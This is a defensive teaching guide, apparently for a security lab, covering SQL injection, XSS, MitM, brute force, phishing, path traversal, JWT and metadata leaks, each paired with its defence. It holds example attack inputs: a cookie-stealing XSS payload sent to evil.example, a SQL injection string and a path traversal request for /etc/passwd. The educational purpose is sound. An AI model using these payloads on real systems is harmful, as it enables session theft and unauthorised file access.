# Common Cyber Attacks & Defences

This document explains the theory behind the most common web and network
vulnerabilities. Understanding these is the first step to securing code.
Every section ends with the defence that stops the attack.

---

## 1. SQL Injection (SQLi)

### The concept
SQL Injection happens when untrusted input is joined directly into a database
query. An attacker can then change the meaning of the query.

**Vulnerable code:**
```python
# BAD: input becomes part of the SQL code
user_input = "admin' OR '1'='1"
query = "SELECT * FROM users WHERE username = '" + user_input + "'"
```

### The defence: parameterised queries
The database treats the value as data, never as code.

```python
# GOOD
cursor.execute("SELECT * FROM users WHERE username = ?", (user_input,))
```

---

## 2. Cross-Site Scripting (XSS)

### The concept
XSS happens when a site renders untrusted text as HTML or JavaScript. The
attacker's script runs in the victim's browser and can steal cookies or
session tokens.

**Example payload:** `<script>fetch('https://evil.example/?c='+document.cookie)</script>`

### The defence: contextual encoding
Escape data for the place where it appears. Frameworks such as Django,
Jinja2 and React do this by default.

```python
from markupsafe import escape
safe = escape(user_text)   # < becomes &lt;
```

Also set a Content-Security-Policy header so injected scripts cannot run.
The **Security Headers** and **Site Audit** modules check this header.

---

## 3. Man-in-the-Middle (MitM)

### The concept
An attacker sits between the user and the server on a shared network. With
plain HTTP, every password and cookie is readable.

### The defence: HTTPS / TLS
TLS encrypts the tunnel. Certificate validation proves the server identity.

- Use HSTS so the browser never falls back to HTTP.
- Check expiry before it breaks your site: the **TLS Checker** shows days left.

---

## 4. Brute Force and Credential Stuffing

### The concept
The attacker tries many passwords, either by guessing or by replaying leaked
password lists against many accounts.

### The defence
- Account lockout after a small number of failures (the **Brute Force Demo**
  shows the lockout stopping the attack).
- Rate limiting per IP and per account.
- Slow, salted hashing: bcrypt, scrypt or Argon2. The **Hash Cracker** shows
  how fast an unsalted hash falls.
- Multi-factor authentication, so a correct password is not enough.

---

## 5. Phishing

### The concept
The attacker sends a message that looks official and pushes the victim to
click a link and type credentials, or to open a malicious attachment.

Common signs: urgency, generic greeting, look-alike domain, raw IP address,
shortened link, and a request to "verify" a password.

### The defence
- Check the real link target, not the link text.
- Use the **Phishing Detector** to score a message and defang its links.
- Never enter a password after arriving from an unexpected message.
- Report the message. Do not forward it.

---

## 6. Path Traversal

### The concept
A file download endpoint that accepts a filename can be tricked into reading
files outside its folder:

```
GET /download?file=../../../../etc/passwd
```

### The defence
- Never trust the name from the user. Map an ID to a stored path.
- Resolve the final path and confirm it stays inside the allowed folder.

```python
base = os.path.realpath("uploads")
target = os.path.realpath(os.path.join(base, user_name))
if not target.startswith(base + os.sep):
    raise ValueError("invalid path")
```

---

## 7. Weak Session and JWT Handling

### The concept
A JSON Web Token is signed, not encrypted. Anyone can read the payload. A
server that accepts `alg: none` lets an attacker forge any token. A token
without `exp` never expires.

### The defence
- Allow-list the algorithms on the server.
- Keep tokens short-lived and check `exp`, `nbf` and `iss`.
- Never put secrets or personal data in the payload.
- Use the **JWT Inspector** to check a token before you ship.

---

## 8. Exposure Through Metadata and "Hidden" Data

### The concept
Photos can carry GPS coordinates and device details in EXIF. Text hidden with
LSB steganography survives normal viewing, and "deleted" files often remain on
disk.

### The defence
- Strip metadata before publishing images: the **EXIF Metadata** module does it.
- Treat any file you publish as public, hidden bits included.
- For sensitive files, overwrite before deletion: the **File Shredder**.

---

## Quick reference

| Attack | Main defence | Module in this lab |
| :----- | :----------- | :----------------- |
| SQL injection | Parameterised queries | — (see code above) |
| XSS | Output encoding + CSP | Security Headers |
| MitM | HTTPS + HSTS | TLS Checker, Site Audit |
| Brute force | Lockout + slow hashing | Brute Force Demo, Hash Cracker |
| Phishing | Verify links, report | Phishing Detector |
| Path traversal | Canonical path check | — (see code above) |
| JWT abuse | Algorithm allow-list + expiry | JWT Inspector |
| Metadata leak | Strip EXIF | EXIF Metadata |
